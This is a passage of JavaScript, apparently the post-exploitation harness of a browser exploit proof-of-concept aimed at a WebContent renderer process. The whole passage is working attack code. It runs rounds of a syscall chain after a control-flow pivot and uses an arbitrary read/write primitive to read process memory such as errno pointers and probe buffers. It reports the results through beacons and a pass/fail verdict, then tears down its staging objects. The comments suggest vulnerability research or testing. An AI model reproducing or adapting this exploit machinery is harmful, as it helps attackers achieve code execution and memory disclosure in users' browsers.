              beacon('POC_ERRNO', `round=${round}|ptr=0x${hex64(errno_ptr)}|read=err`);
              poc_screen('[ERRNO] round=' + round + '|ptr=0x' + hex64(errno_ptr) + '|read=err');
            }
          } else {
            beacon('POC_ERRNO', `round=${round}|ptr=0x${hex64(errno_ptr)}|invalid`);
          }
          flush_beacons();
        }
      }

      // Probe output buffers are read after the final round by default; a
      // payload can ask for them every round with POC_OUTPUT_EACH_ROUND.
      const want_outputs = globalThis.POC_OUTPUT_EACH_ROUND === true || round + 1 >= total_rounds;
      if (want_outputs && globalThis.PROBE_OUTPUTS && Array.isArray(globalThis.PROBE_OUTPUTS)) {
        for (const output of globalThis.PROBE_OUTPUTS) {
          if (!output || !Number.isSafeInteger(output.addr) || !Number.isSafeInteger(output.length)) continue;
          const length = Math.min(Math.max(output.length, 1), 64);
          try {
            const bytes = read_memory(output.addr, length, 'POC_OUT');
            beacon('POC_OUT', `${round_tag}tag=${output.tag || ''}|addr=0x${hex64(output.addr)}|len=${length}|hex=${hex_bytes(bytes)}`);
          } catch (output_error) {
            beacon('POC_OUT', `${round_tag}tag=${output.tag || ''}|addr=0x${hex64(output.addr)}|len=${length}|read=err`);
          }
        }
        flush_beacons();
      }

      if (typeof poc_done === 'function') {
        let done = false;
        try {
          done = poc_done() === true;
        } catch (done_error) {
          beacon('POC_DONE_ERR', String((done_error && done_error.message) || done_error).slice(0, 100));
        }
        if (done) {
          beacon('POC_DONE', `round=${round}|rounds=${executed_rounds}`);
          flush_beacons();
          break;
        }
      }
    }
    // Read the thread-local errno value after the final round's last errno()
    // call. Only the last value is valid: later syscalls overwrite it, so
    // per-call errno capture needs a different harness (see probe90 notes).
    let errno_index = -1;
    if (poc_plan) {
      for (let index = 1; index < poc_plan.length; index++) {
        if (poc_plan[index] && poc_plan[index].tag === 'errno') {
          errno_index = index;
          break;
        }
      }
    }
    if (errno_index > 0) {
      const lo = stage_view.getUint32(RESULT_OFF + errno_index * 8, true);
      const hi = stage_view.getUint32(RESULT_OFF + errno_index * 8 + 4, true);
      const errno_ptr = hi * 4294967296 + lo;
      if (errno_ptr >= 0x800000000 && errno_ptr < 0x900000000) {
        try {
          const errno_bytes = read_memory(errno_ptr, 4, 'POC_ERRNO');
          const errno_text = `ptr=0x${hex64(errno_ptr)}|value=${read_uint32(errno_bytes, 0)}`;
          beacon('POC_ERRNO', errno_text);
          poc_screen('[ERRNO] ' + errno_text);
        } catch (errno_error) {
          beacon('POC_ERRNO', `ptr=0x${hex64(errno_ptr)}|read=err`);
          poc_screen('[ERRNO] ptr=0x' + hex64(errno_ptr) + '|read=err');
        }
      } else {
        beacon('POC_ERRNO', `ptr=0x${hex64(errno_ptr)}|invalid`);
      }
      flush_beacons();
    }

    // POC scripts can collect data produced during the chain (e.g. per-call
    // errno values or a post-pivot probe sequence) and emit their own beacons
    // here. Run this even when the main chain had no extra calls.
    if (typeof poc_finish === 'function') {
      try {
        poc_finish();
      } catch (finish_error) {
        beacon('POC_FINISH_ERR', String((finish_error && finish_error.message) || finish_error).slice(0, 100));
      }
      flush_beacons();
    }

    graph_snapshot = null;
    arw_handoff.properties_context.setLineDash(DASH);
    if (stage_set.delete(stage_face) !== true || stage_set.has(stage_face) === true) throw new Error('STAGE_FACE_DETACH');
    stage_added = false;

    // VERDICT semantics: pivot_result_lo/hi hold ROUND 0's first call result,
    // and every round's plan begins with the getpid probe (calls[0]), so a
    // numeric VERDICT is this WebContent's pid proving the chain ran to
    // completion — a liveness marker, not a syscall return value.  Actual
    // per-call results live in the POC_RESULT beacons (plus per-round
    // POC_ERRNO for the errno()-tagged call).
    verdict(String(pivot_result_lo + pivot_result_hi * 4294967296), 'pass');
  } catch (error) {
    try {
      disarm_stage();
    } catch (ignore_disarm) {}
    if (graph_snapshot) {
      try {
        restore_carrier(graph_snapshot);
      } catch (ignore_restore) {}
    }
    try {
      arw_handoff.properties_context.setLineDash(DASH);
    } catch (ignore_dash) {}
    if (target_added) {
      try {
        stage_set.delete(target);
      } catch (ignore_target) {}
    }
    if (stage_added) {
      try {
        stage_set.delete(stage_face);
      } catch (ignore_stage) {}
    }
    verdict('STAGE_STOP|' + String((error && error.message) || error).slice(0, 160), 'fail');
  }
}
//#endregion
